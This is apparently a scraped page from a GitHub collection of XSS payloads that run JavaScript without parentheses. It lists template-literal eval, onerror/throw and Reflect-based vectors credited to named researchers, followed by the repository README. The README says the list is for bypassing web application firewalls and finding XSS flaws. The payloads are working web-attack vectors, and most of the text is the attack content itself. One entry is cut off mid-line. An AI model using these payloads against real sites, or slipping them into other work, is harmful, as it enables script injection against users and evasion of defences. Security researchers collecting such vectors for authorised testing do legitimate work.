    eval.apply`${[`alert\x2823\x29`]}`
    
---

[Bo0oM](https://twitter.com/i_bo0om/status/687652257609957376)


    setTimeout`alert\x2823\x29`
    setInterval`alert\x2823\x29`
    
---

[Garethheyes](http://www.thespanner.co.uk/2012/05/01/xss-technique-without-parentheses/)

    onerror=alert;throw 23;

---

[Garethheyes](https://twitter.com/garethheyes/status/1560366908754501632?s=20&t=-p-EZTtcQqHBWZ_WKf6icA)

    window.name='javascript:alert\x2823\x29';
    Reflect.set.call`${location}${'href'}${name}`

---

[Garethheyes](https://twitter.com/garethheyes/status/1560348706137948162?s=20&t=-p-EZTtcQqHBWZ_WKf6icA)

    Reflect.apply.call`${alert}${undefined}${[23]}`

---

[Garethheyes](https://twitter.com/garethheyes/status/1536796812073476097?s=20&t=dPlXor6lWkKtDil629FLJg)

    navigation.navigate`javascript:alert\x2823\x29`

---

[Garethheyes](https://twitter.com/garethheyes/status/1408510651321012227?)

    var{haha:onerror=alert}=0;throw 1
    var{a:onerror}={a:alert};throw 1

---

[Garethheyes](https://twitter.com/garethheyes/status/1128974215682637825)

    'alert\x2823\x29'instanceof{[Symbol.hasInstance]:eval}

---

[Garethheyes](https://x.com/garethheyes/status/1712433333743894919)

    Reflect .apply. call`${reportError}${window}${onerror=alert,[23]}`

---
Only Chrome [Garethheyes](http://www.thespanner.co.uk/2012/05/01/xss-technique-without-parentheses/)

    onerror=eval;throw'=alert\x2823\x29';
    
---

Only Safari [Garethheyes](https://x.com/garethheyes/status/1860061735341949440)

    <svg onlo...

---
### Source: RenwaX23_XSS-Payloads

# XSS-Payloads
# [XSS-Payloads Without Parentheses](https://github.com/RenwaX23/XSS-Payloads/blob/master/Without-Parentheses.md)
List of XSS Vectors/Payloads i have been collecting since 2015 from different resources like websites,tweets,books..

You can use them to bypass WAF and find XSS vulnerabilities, i will try to update the list as possible.

I collected most of them and they have real authors, i can't remember where i got each one of them so i can give credit sorry. If you own any payload want to be mentioned or removed just ping me on Twitter.

**Payloads.txt** is no longer updated and most of the payloads are outdated, please refer to [PORTSWIGGER XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) for best XSS payloads

Other good sources for XSS:

[PORTSWIGGER XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)

[HTML5 Security Cheatsheet](https://html5sec.org/)

[XSS Payloads Twitter](https://twitter.com/xsspayloads)

[AwesomeXSS](https://github.com/s0md3v/AwesomeXSS)

[Brutelogic Blog](http://brutelogic.com.br/blog/)

[XSS Cheat Sheet](https://leanpub.com/xss)

[Pgaijin66 XSS-Payloads](https://github.com/Pgaijin66/XSS-Payloads)

[Swisskyrepo PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20injection)

[OWASP XSS](https://www.owasp.org/index.php/XSS_Filter_Evasion_Cheat_Sheet)



Any suggestion or improvements contact me:

[Twitter](https://twitter.com/RenwaX23)
...
